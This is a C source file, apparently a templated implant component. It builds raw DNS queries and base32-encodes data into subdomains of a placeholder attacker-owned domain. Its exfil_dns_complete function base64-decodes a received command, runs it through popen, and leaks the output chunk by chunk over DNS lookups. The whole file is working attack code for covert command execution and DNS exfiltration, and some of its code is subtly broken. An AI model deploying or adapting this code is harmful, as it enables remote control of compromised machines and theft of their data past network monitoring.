#include <stdint.h> // for uint16_t
#include <stdio.h> // for printf
#include <string.h> // for strcat
#include <stdlib.h> // for rand

// For UDP Socket
#include <sys/socket.h>
#include <netinet/in.h>
#include <arpa/inet.h>
#include <unistd.h>

#define TYPE_A 1
#define CLASS_IN 1

typedef struct {
    uint16_t ID;
    uint16_t FLAGS;
    uint16_t QDCOUNT; // specifying the number of entries in the question section.
    uint16_t ANCOUNT; // number of resource records in the answer section.
    uint16_t NSCOUNT; // number of name server resource records in the authority records section
    uint16_t ARCOUNT; // number of resource records in the additional records section.
} DNSHeader;

typedef struct {
    uint16_t QTYPE; // Type of query (A, AAAA, TXT, AXFR etc)
    uint16_t QCLASS; // Class of Query (IN, CS, CH, CS)
} _QUESTION;

typedef struct {
    unsigned char *QNAME;
    _QUESTION *ques;
} DNSQuestion; // useless?

void encodeName(char *hostname, char *retptr){
	int lock = 0 , i;
    //printf("B4");
    char host[100];
    snprintf(host, sizeof(host), "%s%s", hostname, "."); // need to concat both strings
    //printf("AFTER");
	//printf("%s\n", host);
	for(i = 0 ; i < strlen(host) ; i++) 
	{
        //printf("Host %c\n", host[i]);
        
		if(host[i]=='.') 
		{
            //printf("%i\n",i-lock);
			*retptr++ = i-lock;
			for(;lock<i;lock++) 
			{
                //printf("lock %c\n", host[lock]);
				*retptr++=host[lock];
			}
			lock++; // skip the current .
		}
        
        
	}
	*retptr++='\0';
}

void buildQueryNoReceive(char *domain_name, int record_type){
    uint16_t id = 0x1234, numberOfQueries = 1;
    uint16_t flags = 1 << 8;
    char *QNAME;
    DNSHeader *header = NULL; // rest is 0
    _QUESTION *_question = NULL;
    

    // Create buffer that is big enough
    unsigned char buf[200]; // I think max size is 176

    // Write DNS Header to buffer
    // convert everything to network bytes
    header = (DNSHeader *) &buf;
    header->ID = htons(id);
    header->FLAGS = htons(flags);
    header->QDCOUNT = htons(numberOfQueries); // I have one question
    header->ANCOUNT = 0;
    header->NSCOUNT = 0;
    header->ARCOUNT = 0;

    // Write DNS Question to buffer

    // Write QNAME
    QNAME = (char *) &buf[sizeof(DNSHeader)]; // Shift the pointer until after the DNS Header
    encodeName(domain_name, QNAME);

    // Write QTYPE and QCLASS
    _question = (_QUESTION *) &buf[sizeof(DNSHeader) + strlen(QNAME) + 1]; // +2 for the \x00 byte and first digit
    _question->QTYPE = htons(record_type);
    _question->QCLASS = htons(CLASS_IN);

    // printf("Buffer %p\n", &buf);
    // print_byte_block((uint8_t *) &buf, sizeof(DNSHeader) + strlen(QNAME) + 2 + sizeof(_QUESTION));
    // __asm__("int $3");

    // Send Query in UDP packet
    int sockfd;
    struct sockaddr_in servaddr; // Define outgoing socket https://man7.org/linux/man-pages/man3/sockaddr.3type.html
    // Create UDP Socket
    if((sockfd = socket(AF_INET, SOCK_DGRAM, 0)) < 0){ // similar to python. The 0 is for default protocol https://man7.org/linux/man-pages/man3/socket.3p.html
        perror("Socket creation failed");
        exit(-1);
    }

    // not a pointer, so use .
    servaddr.sin_family = AF_INET; // For IPv4
    servaddr.sin_port = htons(53); // converts a 16-bit unsigned integer to network byte order
    inet_pton(AF_INET, "{{dnsResolver}}", &servaddr.sin_addr); // convert ip to network byte order
    // CHANGE THIS! It should point to your resolver 

    // Send UDP Packet Refer https://man7.org/linux/man-pages/man2/send.2.html
    sendto(
        sockfd,
        (char *) buf, // Bytes to send
        sizeof(DNSHeader) + strlen(QNAME) + 1 + sizeof(_QUESTION), // we sent these bytes only
        0,
        (struct sockaddr *) &servaddr,
        (socklen_t ) sizeof(servaddr)
    );
    printf("Sent UDP Packet\n");

    // printf("Reply %p\n", &rcvBuffer);
    // __asm__("int $3");


    // Close socket
    close(sockfd);
}

// Need to rewrie base32 encoder
static unsigned char encode_char(unsigned char c)
{
    static unsigned char base32[] = "{{encodingAlphabet}}"; // Can change this
    return base32[c & 0x1F];  // 0001 1111
}

static size_t min(size_t x, size_t y)
{
    return x < y ? x : y;
}

static int get_octet(int block)
{
    assert(block >= 0 && block < 8);
    return (block*5) / 8;
}

static int get_offset(int block)
{
    assert(block >= 0 && block < 8);
    return (8 - 5 - (5*block) % 8);
}

static unsigned char shift_right(unsigned char byte, signed char offset)
{
    if (offset > 0)
        return byte >>  offset;
    else
        return byte << -offset;
}


static const unsigned char PADDING_CHAR = '=';


static void pad(unsigned char *buf, int len)
{
    for (int i = 0; i < len; i++)
        buf[i] = PADDING_CHAR;
}

static void encode_sequence(const unsigned char *plain, int len, unsigned char *coded)
{
    assert(CHAR_BIT == 8);  // not sure this would work otherwise
    assert(len >= 0 && len <= 5);

    for (int block = 0; block < 8; block++) {
        int octet = get_octet(block);  // figure out which octet this block starts in
        int junk = get_offset(block);  // how many bits do we drop from this octet?

        if (octet >= len) { // we hit the end of the buffer
           //  pad(&coded[block], 8 - block);
            return;
        }

        unsigned char c = shift_right(plain[octet], junk);  // first part

        if (junk < 0  // is there a second part?
        &&  octet < len - 1)  // is there still something to read?
        {
            c |= shift_right(plain[octet+1], 8 + junk);
        }
        coded[block] = encode_char(c);
    }
}

void base32_encode(const unsigned char *plain, size_t len, unsigned char *coded)
{
    // All the hard work is done in encode_sequence(),
    // here we just need to feed it the data sequence by sequence.
    for (size_t i = 0, j = 0; i < len; i += 5, j += 8) {
        encode_sequence(&plain[i], min(len - i, 5), &coded[j]);
    }
}

void exfil_dns(char *message){
    char *parent_domain = ".{{ownedDomain}}"; // Change this
    const char *TABLE = "0123456789abcdef";
    uint8_t index = 0;

    char *buffer = malloc((46-strlen(parent_domain))*3/5); // Base32 will expand the string by 5/3 times.
    if(!buffer){ return; } // buffer fails to be created.
    char result[4096] = {0}; // always set the buffer to 0
    
    size_t message_len = strlen(message);
    size_t offset = 0;

    while (offset < message_len) {
        size_t remaining = message_len - offset + 1;
        size_t chunk_size = 0;
        if(remaining > sizeof(buffer)){
            chunk_size = sizeof(buffer);
        }else{
            chunk_size = remaining;
        }
        // Chunk size -1 to add the index (To fix out of order UDP packets)
        chunk_size -= 1;

        memcpy(buffer, &TABLE[index & 0xF], 1); // First char is index
        memcpy(buffer+1, message + offset, chunk_size);
        base32_encode(buffer, sizeof(buffer) ,result);
        offset += sizeof(buffer) - 1;
        
        int encodedlen = strlen(result);
        strncpy(result+encodedlen, parent_domain, strlen(parent_domain));
        result[encodedlen+strlen(parent_domain)] = '\0';
        //php_printf("%s\n",result);
        buildQueryNoReceive(result, TYPE_A);
        memset(buffer, 0, sizeof(buffer)); // reset buffer
        memset(result, 0, sizeof(result));

        index += 1;
    }     

    free(buffer);
}

int lookup(const char target){
    const char *TABLE = "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/";
    // printf("Looking up %c\n", target);
    if(target == '='){
        return 0;
    }

    char *ptr = strchr(TABLE, target);
    if(ptr != NULL){
        size_t index = ptr - TABLE;
        return index;
    }
    
    return -1; // Not found
}

char * base64decode(char * input){
    size_t length = strlen(input);
    char * decoded_text = malloc(length);
    char * encoded_text;
    
    // snprintf(decoded, sizeof(decoded), "%s", input);

    
    int current = 0;
    int position_decoded_text = 0;

    // Check whether input includes equal
    if(length%4!=0){
        if(length%4==3){
            length += 2;
            encoded_text = malloc(length);
            snprintf(encoded_text, length, "%s%s", input, "=");
        }else if(length%4==2){
            length += 3;
            encoded_text = malloc(length);
            snprintf(encoded_text, length, "%s%s", input, "==");
        }
    }else{
        length += 1;
        encoded_text = malloc(length);
        snprintf(encoded_text, length, "%s", input);
    }
    // printf("%s %c\n", encoded_text, encoded_text[current+3]);
    while((current+3)< length){
        uint32_t chunk = 
            ((uint32_t)(unsigned char) lookup(encoded_text[current])<< 18) |   
            ((uint32_t)(unsigned char) lookup(encoded_text[current+1])<< 12) | 
            ((uint32_t)(unsigned char) lookup(encoded_text[current+2])<< 6) | 
            ((uint32_t)(unsigned char) lookup(encoded_text[current+3]));
        // basically chunk now contains 24 bits (4*6 bits)
 
        // printf("%032b\n", chunk); 
        decoded_text[position_decoded_text++] = (char) (chunk>>16 & 0b11111111); // Shift chunk to the right and get the left most 6 bits
        decoded_text[position_decoded_text++] = (char) (chunk>>8 & 0b11111111);
        decoded_text[position_decoded_text++] = (char) (chunk & 0b11111111);

        current+=4; // go to the next 4 bytes    
    }

    decoded_text[position_decoded_text] = '\0';
    free(encoded_text);
    return decoded_text;
}

void exfil_dns_complete(char *command){
    FILE *fp;
    char buffer[4096] = {0};
    
    char *decoded_command = base64decode(command);
    fp = popen(decoded_command, "r");
    if (fp == NULL) {
        perror("popen failed");
        exit(EXIT_FAILURE);
    }
    free(decoded_command);

    while (fgets(buffer, sizeof(buffer), fp) != NULL) {
        exfil_dns(buffer);
        memset(buffer, 0, sizeof(buffer));
    }     
}

